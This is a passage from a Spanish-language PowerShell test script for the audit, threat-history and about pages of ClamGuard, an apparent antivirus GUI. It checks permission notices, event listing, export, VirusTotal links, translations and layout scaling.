    $auForm = New-Object System.Windows.Forms.Form
    $auForm.ClientSize = New-Object System.Drawing.Size 1000, 700
    $au = New-Object ClamGuard.AuditPage
    $au.Dock = [System.Windows.Forms.DockStyle]::Fill
    $auForm.Controls.Add($au)
    foreach ($c in (Get-Descendants $au)) { $null = $c.Handle }
    $au.Ask = $auAsk
    $au.IsElevated = [Func[bool]]{ $false }
    $au.PolicyQuery = [Func[bool]]{ $false }
    $au.OnPageShown()
    $auCols = @($au.EventsList.Columns | ForEach-Object { $_.Text })
    Check 'Auditoria: pagina con titulo, resumen y lista con estilo' ($au -is [ClamGuard.PageBase] -and $au.Title -eq $auTitle -and -not $au.HostScrolls -and $au.Summary -is [ClamGuard.SummaryCard] -and $au.EventsList -is [ClamGuard.StyledListView] -and $au.EventsList.EmptyText.Length -gt 0) "titulo=$($au.Title)"
    Check 'Auditoria: sin eventos no hay linea de detalle bajo la lista' ($au.EventDetail -eq '' -and -not (Test-OwnVisible $au.EventsList.Parent.Controls[3])) "detalle=$($au.EventDetail)"
    Check 'Auditoria: columnas de eventos' ($auCols.Count -eq 5 -and $auCols[1] -eq 'Usuario' -and $auCols[4] -eq 'Proceso') ($auCols -join ',')
    Check 'Auditoria: opciones Lectura, Escritura y Ejecucion activadas como en el dialogo' ($au.ReadSwitch.Checked -and $au.WriteSwitch.Checked -and $au.ExecuteSwitch.Checked -and $au.SelectedRights -eq 'Read,Write,ExecuteFile' -and $au.SelectedAccount -eq 'S-1-1-0' -and $au.UserBox.Items.Count -eq 2) "permisos=$($au.SelectedRights)"
    $au.ReadSwitch.Checked = $false; $au.WriteSwitch.Checked = $false; $au.ExecuteSwitch.Checked = $false
    $au.UserBox.SelectedIndex = 1
    Check 'Auditoria: sin opciones se audita la lectura; usuario actual por nombre' ($au.SelectedRights -eq 'Read' -and $au.SelectedAccount -eq [Environment]::UserName) "permisos=$($au.SelectedRights) cuenta=$($au.SelectedAccount)"
    $au.ReadSwitch.Checked = $true; $au.WriteSwitch.Checked = $true; $au.ExecuteSwitch.Checked = $true
    $au.UserBox.SelectedIndex = 0

    # Sin permisos de administrador: aviso en la pagina y el mismo mensaje que el dialogo.
    Check 'Auditoria: sin permisos el resumen y el aviso lo dicen' ($au.Summary.Pill.Text -eq 'Sin permisos' -and $au.AdminNoticeShown) "pill=$($au.Summary.Pill.Text)"
    foreach ($b in @($au.EnableButton, $au.DisableButton, $au.ApplyButton, $au.ReadEventsButton)) {
        $script:auAsks.Clear()
        $onClick.Invoke($b, @([EventArgs]::Empty))
        Check "Auditoria: sin permisos '$($b.Text)' avisa y no actua" ((-not $au.ActionRunning) -and $script:auAsks.Count -eq 1 -and $script:auAsks[0] -eq 'Se necesitan permisos de administrador.') "avisos=$($script:auAsks -join ' | ')"
    }

    $au.IsElevated = [Func[bool]]{ $true }
    $au.PolicyQuery = [Func[bool]]{ $true }
    $au.OnPageShown()
    Check 'Auditoria: activa en verde y sin aviso de permisos' ($au.Summary.Pill.Text -eq 'Activa' -and -not $au.AdminNoticeShown) "pill=$($au.Summary.Pill.Text)"
    $au.PolicyQuery = [Func[bool]]{ $false }
    $au.OnPageShown()
    Check 'Auditoria: desactivada en gris' ($au.Summary.Pill.Text -eq 'Desactivada') "pill=$($au.Summary.Pill.Text)"

    # Ocupado: acciones deshabilitadas con aviso.
    Check 'Auditoria: libre sin aviso y con acciones' ((-not $au.BusyNoticeShown) -and $au.EnableButton.Enabled -and $au.DisableButton.Enabled -and $au.ApplyButton.Enabled -and $au.ReadEventsButton.Enabled -and $au.BrowseButton.Enabled)
    $au.SetAppBusy($true)
    Check 'Auditoria: ocupado deshabilita las acciones y muestra el aviso' ($au.BusyNoticeShown -and -not $au.EnableButton.Enabled -and -not $au.DisableButton.Enabled -and -not $au.ApplyButton.Enabled -and -not $au.ReadEventsButton.Enabled)
    $script:auAsks.Clear()
    $onClick.Invoke($au.ApplyButton, @([EventArgs]::Empty))
    $onClick.Invoke($au.ReadEventsButton, @([EventArgs]::Empty))
    Check 'Auditoria: ocupado no se actua' ((-not $au.ActionRunning) -and $script:auAsks.Count -eq 0)
    $au.SetAppBusy($false)
    Check 'Auditoria: al terminar se habilitan otra vez' ((-not $au.BusyNoticeShown) -and $au.EnableButton.Enabled -and $au.ReadEventsButton.Enabled)

    # Leer eventos ahora: accion de la pagina (ocupa la ventana) y los eventos se listan.
    $auQueue = New-Object AuditEventQueue
    $auQueue.Pending.Add((New-AuditEvent 'EQUIPO\ana' 'C:\datos\informe.docx' 0x2 'C:\Windows\explorer.exe'))
    $auQueue.Pending.Add((New-AuditEvent 'EQUIPO\ana' 'C:\datos\nota.txt' 0x10000 ''))
    $au.EventReader = $auQueue.Reader
    $script:auRun = New-Object System.Collections.ArrayList
    $au.ActionRunningHandler = [Action[bool, string]]{ param($r, $s) [void]$script:auRun.Add($r) }
    Set-UiContext
    $onClick.Invoke($au.ReadEventsButton, @([EventArgs]::Empty))
    $auStarted = $au.ActionRunning
    $watch = [Diagnostics.Stopwatch]::StartNew()
    while (($au.ActionRunning -or $au.IsReading) -and $watch.ElapsedMilliseconds -lt 20000) { [System.Windows.Forms.Application]::DoEvents(); Start-Sleep -Milliseconds 20 }
    $auItems = $au.EventsList.Items
    Check 'Auditoria: leer eventos ocupa la ventana y lista los eventos' ($auStarted -and (-not $au.ActionRunning) -and $script:auRun.Count -eq 2 -and $auItems.Count -eq 2 -and $auItems[0].SubItems[1].Text -eq 'EQUIPO\ana' -and $auItems[0].SubItems[3].Text -eq 'C:\datos\informe.docx' -and $auItems[0].SubItems[4].Text -eq 'explorer.exe') "filas=$($auItems.Count) avisos=$($script:auRun -join ',')"
    Check 'Auditoria: el resumen cuenta los eventos leidos' ($au.Summary.Detail.Contains('2') -and $au.EventsStatus.Contains('2')) "detalle=$($au.Summary.Detail) estado=$($au.EventsStatus)"
    Set-UiContext
    $onClick.Invoke($au.ReadEventsButton, @([EventArgs]::Empty))
    $watch = [Diagnostics.Stopwatch]::StartNew()
    while (($au.ActionRunning -or $au.IsReading) -and $watch.ElapsedMilliseconds -lt 20000) { [System.Windows.Forms.Application]::DoEvents(); Start-Sleep -Milliseconds 20 }
    Check 'Auditoria: sin eventos nuevos lo dice y conserva la lista' ($au.EventsList.Items.Count -eq 2 -and $au.EventsStatus.Contains('No hay eventos nuevos')) "estado=$($au.EventsStatus)"

    # Lectura automatica (cada minuto): no ocupa la ventana.
    $auQueue.Pending.Add((New-AuditEvent 'EQUIPO\luis' 'C:\datos\app.exe' 0x20 'C:\Windows\System32\cmd.exe'))
    $script:auRun.Clear()
    Set-UiContext
    $au.PollEvents()
    $watch = [Diagnostics.Stopwatch]::StartNew()
    while ($au.IsReading -and $watch.ElapsedMilliseconds -lt 20000) { [System.Windows.Forms.Application]::DoEvents(); Start-Sleep -Milliseconds 20 }
    Check 'Auditoria: la lectura automatica no ocupa la ventana' ($script:auRun.Count -eq 0 -and $au.EventsList.Items.Count -eq 3 -and $au.EventsList.Items[0].SubItems[1].Text -eq 'EQUIPO\luis') "filas=$($au.EventsList.Items.Count) avisos=$($script:auRun.Count)"
    # El temporizador no lee con la ventana oculta (bandeja) o minimizada.
    $auReads = $auQueue.Reads
    Set-UiContext
    $au.PollTick()
    Check 'Auditoria: con la ventana oculta el temporizador no lee eventos' ((-not $au.IsReading) -and $auQueue.Reads -eq $auReads) "lecturas=$($auQueue.Reads - $auReads)"
    # Una lectura automatica en marcha no apaga Activar, Desactivar ni Aplicar; leer a mano se rechaza.
    $auReadingField = [ClamGuard.AuditPage].GetField('_reading', [Reflection.BindingFlags]'NonPublic,Instance')
    $auReadingField.SetValue($au, $true)
    $au.SetAppBusy($false)
    $script:auAsks.Clear(); $script:auRun.Clear()
    $auReads = $auQueue.Reads
    $onClick.Invoke($au.ReadEventsButton, @([EventArgs]::Empty))
    Check 'Auditoria: durante la lectura automatica se puede cambiar la directiva y no se lee a mano' ((-not $au.ActionRunning) -and $script:auAsks.Count -eq 0 -and $script:auRun.Count -eq 0 -and $auQueue.Reads -eq $auReads -and $au.ApplyButton.Enabled -and $au.EnableButton.Enabled -and $au.DisableButton.Enabled -and -not $au.ReadEventsButton.Enabled) "accion=$($au.ActionRunning) avisos=$($script:auAsks.Count) aplicar=$($au.ApplyButton.Enabled) leer=$($au.ReadEventsButton.Enabled)"
    $auReadingField.SetValue($au, $false)
    $au.SetAppBusy($false)
    $au.SetAppBusy($true)
    $auQueue.Pending.Add((New-AuditEvent 'EQUIPO\luis' 'C:\datos\b.exe' 0x20 ''))
    $auReads = $auQueue.Reads
    $au.PollEvents()
    Check 'Auditoria: ocupado no se leen eventos automaticamente' ((-not $au.IsReading) -and $auQueue.Reads -eq $auReads -and $auQueue.Pending.Count -eq 1)
    $au.SetAppBusy($false)
    # La siguiente lectura parte de cuando empezo la anterior, no de cuando acabo.
    $auQueue.DelayMs = 400
    Set-UiContext
    $au.PollEvents()
    $watch = [Diagnostics.Stopwatch]::StartNew()
    while ($au.IsReading -and $watch.ElapsedMilliseconds -lt 20000) { [System.Windows.Forms.Application]::DoEvents(); Start-Sleep -Milliseconds 20 }
    $auFirstCall = $auQueue.LastCall
    $auQueue.DelayMs = 0
    Set-UiContext
    $au.PollEvents()
    $watch = [Diagnostics.Stopwatch]::StartNew()
    while ($au.IsReading -and $watch.ElapsedMilliseconds -lt 20000) { [System.Windows.Forms.Application]::DoEvents(); Start-Sleep -Milliseconds 20 }
    Check 'Auditoria: la siguiente lectura empieza donde empezo la anterior' ($auQueue.LastSince -le $auFirstCall) "desde=$($auQueue.LastSince.ToString('o')) anterior=$($auFirstCall.ToString('o'))"

    $auForm.Scale((New-Object System.Drawing.SizeF 1.5, 1.5))
    $auForm.PerformLayout()
    $auCards = @(Get-Descendants $au | Where-Object { $_ -is [ClamGuard.SectionCard] })
    $auOverflow = New-Object System.Collections.ArrayList
    foreach ($card in $auCards) { foreach ($o in (Get-CardOverflow $card)) { [void]$auOverflow.Add($card.Title + ': ' + $o) } }
    Check 'Auditoria: nada se sale de su tarjeta al 150 %' ($auCards.Count -eq 2 -and $auOverflow.Count -eq 0) ("tarjetas=$($auCards.Count) " + (($auOverflow | Select-Object -First 3) -join ' / '))
} catch {
    Check 'Auditoria: las pruebas de la pagina se ejecutan sin errores' $false $_.Exception.Message
} finally {
    if ($auForm -ne $null) { $auForm.Dispose() }
}

# Barrido en ingles: ningun texto visible en espanol.
$auEnForm = $null
try {
    [ClamGuard.L10n]::Load('en')
    $auEnForm = New-Object System.Windows.Forms.Form
    $auEnForm.ClientSize = New-Object System.Drawing.Size 1000, 700
    $auEn = New-Object ClamGuard.AuditPage
    $auEn.Dock = [System.Windows.Forms.DockStyle]::Fill
    $auEnForm.Controls.Add($auEn)
    foreach ($c in (Get-Descendants $auEn)) { $null = $c.Handle }
    [ClamGuard.L10n]::Apply($auEnForm)
    $auEn.IsElevated = [Func[bool]]{ $false }
    $auEn.OnPageShown()
    $auEn.SetAppBusy($true)
    $spanish = @('Usuario', 'Proceso', 'Lectura', 'Escritura', 'Eventos', 'Activa', 'Desactivada', 'Sin permisos', 'Examinar', 'Fecha y hora')
    $auUntranslated = New-Object System.Collections.ArrayList
    $auTexts = New-Object System.Collections.ArrayList
    foreach ($c in (Get-Descendants $auEn)) {
        if ($c -is [System.Windows.Forms.TextBoxBase]) { continue }
        [void]$auTexts.Add([string]$c.Text)
        if ($c -is [System.Windows.Forms.ComboBox]) { foreach ($it in $c.Items) { [void]$auTexts.Add([string]$it) } }
        if ($c -is [System.Windows.Forms.ListView]) {
            [void]$auTexts.Add($c.EmptyText)
            foreach ($col in $c.Columns) { [void]$auTexts.Add($col.Text) }
        }
    }
    [void]$auTexts.Add($auEn.Subtitle); [void]$auTexts.Add($auEn.Summary.Detail); [void]$auTexts.Add($auEn.Summary.Pill.Text)
    $auEn.SetAppBusy($false)
    $auEn.IsElevated = [Func[bool]]{ $true }
    $auEn.PolicyQuery = [Func[bool]]{ $true }
    $auEn.OnPageShown()
    [void]$auTexts.Add($auEn.Summary.Detail); [void]$auTexts.Add($auEn.Summary.Pill.Text)
    $auEnQueue = New-Object AuditEventQueue
    $auEnQueue.Pending.Add((New-AuditEvent 'PC\ana' 'C:\x.txt' 0x1 'C:\Windows\notepad.exe'))
    $auEn.EventReader = $auEnQueue.Reader
    Set-UiContext
    $onClick.Invoke($auEn.ReadEventsButton, @([EventArgs]::Empty))
    $watch = [Diagnostics.Stopwatch]::StartNew()
    while (($auEn.ActionRunning -or $auEn.IsReading) -and $watch.ElapsedMilliseconds -lt 20000) { [System.Windows.Forms.Application]::DoEvents(); Start-Sleep -Milliseconds 20 }
    if ($auEn.EventsList.Items.Count -gt 0) {
        $auEn.EventsList.Items[0].Selected = $true
        foreach ($s in $auEn.EventsList.Items[0].SubItems) { [void]$auTexts.Add($s.Text) }
    }
    [void]$auTexts.Add($auEn.Summary.Detail); [void]$auTexts.Add($auEn.EventsStatus); [void]$auTexts.Add($auEn.EventDetail)
    foreach ($t in $auTexts) {
        if ([string]::IsNullOrEmpty($t)) { continue }
        if ($t.IndexOfAny($accents) -ge 0 -or $spanish -contains $t -or $t.Contains('evento') -or $t.Contains('Carpeta') -or $t.Contains('proceso') -or $t.Contains('Proceso')) { [void]$auUntranslated.Add($t) }
    }
    Check 'Auditoria: todo traducido al ingles' ($auUntranslated.Count -eq 0 -and $auTexts.Count -gt 20) ("sin traducir: " + (($auUntranslated | Select-Object -First 4) -join ' / '))
} catch {
    Check 'Auditoria: la prueba en ingles se ejecuta sin errores' $false $_.Exception.Message
} finally {
    if ($auEnForm -ne $null) { $auEnForm.Dispose() }
    [ClamGuard.L10n]::Load('es-ES')
}

Section 'Interfaz: pagina Historial'
Check 'HistoryDialog ya no existe' ($asm.GetType('ClamGuard.HistoryDialog') -eq $null)
Check 'TextReportDialog sigue existiendo' ($asm.GetType('ClamGuard.TextReportDialog') -ne $null)
$hpFile = [ClamGuard.AppPaths]::ThreatHistoryFile
$hpSaved = $hpFile + '.guardado'
$script:hpAsks = New-Object System.Collections.ArrayList
$script:hpUrls = New-Object System.Collections.ArrayList
$script:hpShown = New-Object System.Collections.ArrayList
$script:hpExportTo = $null
$hpAsk = { param($t, $c, $b, $i)
    [void]$script:hpAsks.Add([string]$t)
    if ($b -eq [System.Windows.Forms.MessageBoxButtons]::YesNo) { [System.Windows.Forms.DialogResult]::Yes } else { [System.Windows.Forms.DialogResult]::OK }
}
function Select-HpItem($page, $threat) {
    foreach ($it in $page.List.Items) { $it.Selected = $false }
    $found = @($page.List.Items | Where-Object { $_.SubItems[1].Text -eq $threat })
    if ($found.Count -gt 0) { $found[0].Selected = $true; $found[0].Focused = $true }
    return ($found.Count -gt 0)
}
function New-HistoryTestPage {
    $p = New-Object ClamGuard.HistoryPage
    $p.Ask = $hpAsk
    $p.OpenUrl = [Action[string]]{ param($u) [void]$script:hpUrls.Add($u) }
    $p.RevealFile = [Action[string]]{ param($f) [void]$script:hpShown.Add($f) }
    $p.PickExportFile = [Func[bool, string, string]]{ param($html, $name) $script:hpExportTo }
    return $p
}
$hpForm = $null
try {
    if (Test-Path $hpFile) { Move-Item $hpFile $hpSaved -Force }
    $hpForm = New-Object System.Windows.Forms.Form
    $hpForm.ClientSize = New-Object System.Drawing.Size 1000, 700
    $hp = New-HistoryTestPage
    $hp.Dock = [System.Windows.Forms.DockStyle]::Fill
    $hpForm.Controls.Add($hp)
    foreach ($c in (Get-Descendants $hp)) { $null = $c.Handle }
    $hpCols = @($hp.List.Columns | ForEach-Object { $_.Text })
    $accion = 'Acci' + [char]0x00F3 + 'n'
    Check 'Historial: pagina con titulo, resumen y lista con estilo' ($hp -is [ClamGuard.PageBase] -and $hp.Title -eq 'Historial' -and -not $hp.HostScrolls -and $hp.Summary -is [ClamGuard.SummaryCard] -and $hp.Summary.Title -eq 'Historial de amenazas' -and $hp.List -is [ClamGuard.StyledListView]) "titulo=$($hp.Title)"
    Check 'Historial: mismas columnas que el dialogo' ($hpCols.Count -eq 4 -and $hpCols[0] -eq 'Fecha' -and $hpCols[1] -eq 'Amenaza' -and $hpCols[2] -eq $accion -and $hpCols[3] -eq 'Ruta') ($hpCols -join ',')

    $hp.OnPageShown()
    Check 'Historial: vacio muestra el estado vacio y la pildora Sin amenazas' ($hp.List.Items.Count -eq 0 -and $hp.List.EmptyText.Length -gt 0 -and $hp.Summary.Pill.Text -eq 'Sin amenazas' -and $hp.RecordCount -eq 0) "pill=$($hp.Summary.Pill.Text) filas=$($hp.List.Items.Count)"
    $script:hpAsks.Clear()
    $onClick.Invoke($hp.ExportCsvButton, @([EventArgs]::Empty))
    Check 'Historial: exportar sin registros avisa' ($script:hpAsks.Count -eq 1 -and $script:hpAsks[0] -eq 'No hay registros que exportar.') ($script:hpAsks -join ' | ')

    [ClamGuard.ThreatHistory]::Add('C:\pruebas\factura.exe', 'Win.Test.Historial-1', 'cuarentena', ('cd' * 32))
    Check 'Historial: la lista no cambia sola' ($hp.List.Items.Count -eq 0)
    $hp.OnPageHidden()
    $hp.OnPageShown()
    $hpRow = @($hp.List.Items | Where-Object { $_.SubItems[1].Text -eq 'Win.Test.Historial-1' })
    Check 'Historial: al volver a la pagina aparece el registro nuevo' ($hp.List.Items.Count -eq 1 -and $hpRow.Count -eq 1 -and $hpRow[0].SubItems[2].Text -eq 'cuarentena' -and $hpRow[0].SubItems[3].Text -eq 'C:\pruebas\factura.exe' -and $hpRow[0].Text.Length -gt 0) "filas=$($hp.List.Items.Count)"
    Check 'Historial: el resumen cuenta las detecciones' ($hp.Summary.Pill.Text -eq '1 detecci' + [char]0x00F3 + 'n' -and $hp.Summary.Detail.Length -gt 0 -and $hp.Subtitle.Contains('1 registro(s)')) "pill=$($hp.Summary.Pill.Text) detalle=$($hp.Summary.Detail) sub=$($hp.Subtitle)"

    # Ocupada la aplicacion la pagina sigue funcionando; al terminar se relee el historial.
    $hp.SetAppBusy($true)
    [ClamGuard.ThreatHistory]::Add('C:\pruebas\otro.exe', 'Win.Test.Historial-2', 'eliminado', '')
    Check 'Historial: ocupada la aplicacion, las acciones siguen disponibles' ($hp.RefreshButton.Enabled -and $hp.ExportCsvButton.Enabled -and $hp.ExportHtmlButton.Enabled -and $hp.List.Enabled -and $hp.Enabled)
    $hp.SetAppBusy($false)
    Check 'Historial: al terminar la operacion se ven las detecciones nuevas' ($hp.List.Items.Count -eq 2 -and $hp.Summary.Pill.Text -eq '2 detecciones') "filas=$($hp.List.Items.Count) pill=$($hp.Summary.Pill.Text)"
    $hp.OnPageHidden()
    $hp.SetAppBusy($true)
    [ClamGuard.ThreatHistory]::Add('C:\pruebas\oculto.exe', 'Win.Test.Historial-3', 'eliminado', '')
    $hp.SetAppBusy($false)
    Check 'Historial: oculta, no se relee al terminar la operacion' ($hp.List.Items.Count -eq 2)
    $hp.OnPageShown()
    Check 'Historial: el registro mas reciente va primero' ($hp.List.Items.Count -eq 3 -and $hp.List.Items[0].SubItems[1].Text -eq 'Win.Test.Historial-3')
    # Sacar de la cuarentena, restaurar o ignorar no son detecciones nuevas.
    [ClamGuard.ThreatHistory]::Add('C:\pruebas\factura.exe', 'Win.Test.Historial-1', 'eliminada de la cuarentena (caducada)', ('cd' * 32))
    [ClamGuard.ThreatHistory]::Add('C:\pruebas\excluido.exe', 'Win.Test.Historial-4', 'ignorada (excluida)', '')
    [ClamGuard.ThreatHistory]::Add('C:\pruebas\otro.exe', 'Win.Test.Historial-2', 'restaurado', '')
    $hp.OnPageHidden()
    $hp.OnPageShown()
    Check 'Historial: solo se cuentan las detecciones reales' ($hp.List.Items.Count -eq 6 -and $hp.Summary.Pill.Text -eq '3 detecciones') "filas=$($hp.List.Items.Count) pill=$($hp.Summary.Pill.Text)"

    # VirusTotal: sin seleccion deshabilitado; sin huella avisa; con huella pregunta y abre.
    foreach ($it in $hp.List.Items) { $it.Selected = $false }
    Check 'Historial: sin seleccion no se consulta VirusTotal' (-not $hp.VirusTotalButton.Enabled)
    $null = Select-HpItem $hp 'Win.Test.Historial-2'
    $script:hpAsks.Clear(); $script:hpUrls.Clear()
    $onClick.Invoke($hp.VirusTotalButton, @([EventArgs]::Empty))
    Check 'Historial: registro sin huella avisa y no abre nada' ($script:hpAsks.Count -eq 1 -and $script:hpAsks[0].Contains('SHA-256') -and $script:hpUrls.Count -eq 0) ($script:hpAsks -join ' | ')
    $null = Select-HpItem $hp 'Win.Test.Historial-1'
    $script:hpAsks.Clear(); $script:hpUrls.Clear()
    $onClick.Invoke($hp.VirusTotalButton, @([EventArgs]::Empty))
    Check 'Historial: con huella pregunta y abre VirusTotal' ($script:hpAsks.Count -eq 1 -and $script:hpAsks[0].Contains(('cd' * 32)) -and $script:hpUrls.Count -eq 1 -and $script:hpUrls[0] -like 'https://www.virustotal.com/gui/file/*') ($script:hpAsks -join ' | ')

    # Exportar CSV y HTML: se elige el archivo, se escribe y se muestra en el Explorador.
    $script:hpExportTo = Join-Path $work 'historial-pagina.csv'
    $script:hpShown.Clear(); $script:hpAsks.Clear()
    $onClick.Invoke($hp.ExportCsvButton, @([EventArgs]::Empty))
    $csvOk = (Test-Path $script:hpExportTo) -and ((Get-Content $script:hpExportTo -Raw).Contains('Win.Test.Historial-2'))
    Check 'Historial: exportar CSV escribe el archivo y lo muestra' ($csvOk -and $script:hpShown.Count -eq 1 -and $script:hpShown[0] -eq $script:hpExportTo -and $script:hpAsks.Count -eq 0) "avisos=$($script:hpAsks -join ' | ')"
    $script:hpExportTo = Join-Path $work 'historial-pagina.html'
    $onClick.Invoke($hp.ExportHtmlButton, @([EventArgs]::Empty))
    Check 'Historial: exportar HTML escribe el archivo' ((Test-Path $script:hpExportTo) -and ((Get-Content $script:hpExportTo -Raw).Contains('Win.Test.Historial-1')) -and $script:hpShown.Count -eq 2)
    $script:hpExportTo = $null
    $script:hpShown.Clear()
    $onClick.Invoke($hp.ExportCsvButton, @([EventArgs]::Empty))
    Check 'Historial: cancelar la exportacion no hace nada' ($script:hpShown.Count -eq 0)
    $script:hpExportTo = Join-Path $work 'no-existe\sub\historial.csv'
    $script:hpAsks.Clear()
    $onClick.Invoke($hp.ExportCsvButton, @([EventArgs]::Empty))
    Check 'Historial: un error al exportar se avisa' ($script:hpAsks.Count -eq 1 -and $script:hpAsks[0].StartsWith('No se pudo exportar: ')) ($script:hpAsks -join ' | ')
    $script:hpExportTo = $null

    $hpForm.Scale((New-Object System.Drawing.SizeF 1.5, 1.5))
    $hpForm.PerformLayout()
    $hpCards = @(Get-Descendants $hp | Where-Object { $_ -is [ClamGuard.SectionCard] })
    $hpOverflow = New-Object System.Collections.ArrayList
    foreach ($card in $hpCards) { foreach ($o in (Get-CardOverflow $card)) { [void]$hpOverflow.Add($card.Title + ': ' + $o) } }
    Check 'Historial: nada se sale de su tarjeta al 150 %' ($hpCards.Count -eq 2 -and $hpOverflow.Count -eq 0) ("tarjetas=$($hpCards.Count) " + (($hpOverflow | Select-Object -First 3) -join ' / '))
} catch {
    Check 'Historial: las pruebas de la pagina se ejecutan sin errores' $false $_.Exception.Message
} finally {
    if ($hpForm -ne $null) { $hpForm.Dispose() }
}

# Barrido en ingles: ningun texto visible en espanol.
$hpEnForm = $null
try {
    [ClamGuard.L10n]::Load('en')
    $hpEnForm = New-Object System.Windows.Forms.Form
    $hpEnForm.ClientSize = New-Object System.Drawing.Size 1000, 700
    $hpEn = New-HistoryTestPage
    $hpEn.Dock = [System.Windows.Forms.DockStyle]::Fill
    $hpEnForm.Controls.Add($hpEn)
    foreach ($c in (Get-Descendants $hpEn)) { $null = $c.Handle }
    [ClamGuard.L10n]::Apply($hpEnForm)
    $hpEn.OnPageShown()
    $null = Select-HpItem $hpEn 'Win.Test.Historial-1'
    $spanish = @('Actualizar', 'Fecha', 'Amenaza', 'Ruta', 'Exportar CSV', 'Exportar HTML', 'Ver en VirusTotal', 'Detecciones', 'cuarentena', 'eliminado', 'Historial')
    $hpUntranslated = New-Object System.Collections.ArrayList
    $hpTexts = New-Object System.Collections.ArrayList
    foreach ($c in (Get-Descendants $hpEn)) {
        if ($c -is [System.Windows.Forms.TextBoxBase]) { continue }
        [void]$hpTexts.Add([string]$c.Text)
        if ($c -is [System.Windows.Forms.ListView]) {
            [void]$hpTexts.Add($c.EmptyText)
            foreach ($col in $c.Columns) { [void]$hpTexts.Add($col.Text) }
            foreach ($it in $c.Items) { [void]$hpTexts.Add($it.SubItems[2].Text) }
        }
    }
    [void]$hpTexts.Add($hpEn.Subtitle); [void]$hpTexts.Add($hpEn.Summary.Detail); [void]$hpTexts.Add($hpEn.Summary.Pill.Text)
    foreach ($t in $hpTexts) {
        if ([string]::IsNullOrEmpty($t)) { continue }
        if ($t.IndexOfAny($accents) -ge 0 -or $spanish -contains $t -or $t.Contains('registro') -or $t.Contains('detecci') -or $t.Contains('amenaza')) { [void]$hpUntranslated.Add($t) }
    }
    Move-Item $hpFile ($hpFile + '.en') -Force
    $hpEn.RefreshRecords()
    $hpEmptyTexts = @($hpEn.List.EmptyText, $hpEn.Summary.Detail, $hpEn.Summary.Pill.Text, $hpEn.Subtitle)
    Move-Item ($hpFile + '.en') $hpFile -Force
    foreach ($t in $hpEmptyTexts) { if ($t.IndexOfAny($accents) -ge 0 -or $t.Contains('amenaza') -or $t.Contains('Sin ')) { [void]$hpUntranslated.Add($t) } }
    Check 'Historial: todo traducido al ingles' ($hpUntranslated.Count -eq 0 -and $hpTexts.Count -gt 12 -and $hpEmptyTexts[2] -eq 'No threats') ("sin traducir: " + (($hpUntranslated | Select-Object -First 4) -join ' / ') + " vacio=" + ($hpEmptyTexts -join ' | '))
} catch {
    Check 'Historial: la prueba en ingles se ejecuta sin errores' $false $_.Exception.Message
} finally {
    if ($hpEnForm -ne $null) { $hpEnForm.Dispose() }
    [ClamGuard.L10n]::Load('es-ES')
    if (Test-Path $hpFile) { Remove-Item $hpFile -Force }
    if (Test-Path $hpSaved) { Move-Item $hpSaved $hpFile -Force }
}

Section 'Interfaz: pagina Acerca de'
$onLinkClicked = [System.Windows.Forms.LinkLabel].GetMethod('OnLinkClicked', [Reflection.BindingFlags]'NonPublic,Instance')
$abForm = $null
try {
    $abForm = New-Object System.Windows.Forms.Form
    $abForm.ClientSize = New-Object System.Drawing.Size 1000, 700
    $ab = New-Object ClamGuard.AboutPage
    $ab.Dock = [System.Windows.Forms.DockStyle]::Fill
    $abForm.Controls.Add($ab)
    foreach ($c in (Get-Descendants $ab)) { $null = $c.Handle }
    $script:abUrls = New-Object System.Collections.ArrayList
    $ab.OpenUrl = [Action[string]]{ param($u) [void]$script:abUrls.Add($u) }
    $ab.OnPageShown()
    $version = [ClamGuard.AppPaths]::ProductVersion
    Check 'Acerca de: pagina con resumen de ClamGuard y su version' ($ab -is [ClamGuard.PageBase] -and $ab.Title -eq 'Acerca de' -and $ab.Summary -is [ClamGuard.SummaryCard] -and $ab.Summary.Title -eq 'ClamGuard' -and $ab.Summary.Pill.Text.Contains($version) -and $ab.Subtitle.Contains($version)) "pill=$($ab.Summary.Pill.Text) sub=$($ab.Subtitle)"
    $abUrlsShown = @($ab.LinkLabels | ForEach-Object { $_.Text })
    $expectedUrls = @('https://github.com/davidcasascompetenciadigital-prog', 'https://www.youtube.com/@Competencia_Digital', 'https://www.twitch.tv/davidcasasm')
    Check 'Acerca de: los enlaces de la ventana anterior' ($abUrlsShown.Count -eq 3 -and @($expectedUrls | Where-Object { $abUrlsShown -notcontains $_ }).Count -eq 0) ($abUrlsShown -join ', ')
    foreach ($l in $ab.LinkLabels) { $onLinkClicked.Invoke($l, [object[]]@([System.Windows.Forms.LinkLabelLinkClickedEventArgs]::new($l.Links[0]))) }
    Check 'Acerca de: cada enlace abre su direccion' ($script:abUrls.Count -eq 3 -and ($script:abUrls -join ',') -eq ($abUrlsShown -join ',')) ($script:abUrls -join ', ')
    $abAll = (@(Get-Descendants $ab | ForEach-Object { [string]$_.Text }) + @($ab.Summary.Detail)) -join ' '
    $abNeeded = @('David Casas M', 'Creative Commons', 'GRATUITO', 'Cisco Talos', 'fuentes oficiales', 'Windows Defender', 'notificaci')
    $abMissing = @($abNeeded | Where-Object { -not $abAll.Contains($_) })
    Check 'Acerca de: autor, licencia y creditos de la ventana anterior' ($abMissing.Count -eq 0 -and -not $abAll.Contains('lo pausa y lo reactiva')) ("faltan: " + ($abMissing -join ', '))
    $abCreditEs = 'Continuado por Christiam: una readaptaci' + [char]0x00F3 + 'n m' + [char]0x00E1 + 's completa sobre la base de David Casas, con funciones nuevas y mejoradas, y con Windows Defender y ClamGuard funcionando juntos para reforzar la seguridad.'
    Check 'Acerca de: credito a Christiam junto al de David Casas (es)' ($ab.Summary.Detail.Contains('Creado por David Casas M') -and $ab.Summary.Detail.Contains($abCreditEs) -and $ab.Summary.Detail.IndexOf($abCreditEs) -gt $ab.Summary.Detail.IndexOf('Creado por David Casas M')) $ab.Summary.Detail
    Check 'Acerca de: sin boton Cerrar'(@(Get-Descendants $ab | Where-Object { $_.Text -eq 'Cerrar' }).Count -eq 0)
    $abForm.Scale((New-Object System.Drawing.SizeF 1.5, 1.5))
    $abForm.PerformLayout()
    $abCards = @(Get-Descendants $ab | Where-Object { $_ -is [ClamGuard.SectionCard] })
    $abOverflow = New-Object System.Collections.ArrayList
    foreach ($card in $abCards) { foreach ($o in (Get-CardOverflow $card)) { [void]$abOverflow.Add($card.Title + ': ' + $o) } }
    Check 'Acerca de: nada se sale de sus tarjetas al 150 %' ($abCards.Count -ge 2 -and $abOverflow.Count -eq 0) ("tarjetas=$($abCards.Count) " + (($abOverflow | Select-Object -First 3) -join ' / '))
} catch {
    Check 'Acerca de: las pruebas de la pagina se ejecutan sin errores' $false $_.Exception.Message
} finally {
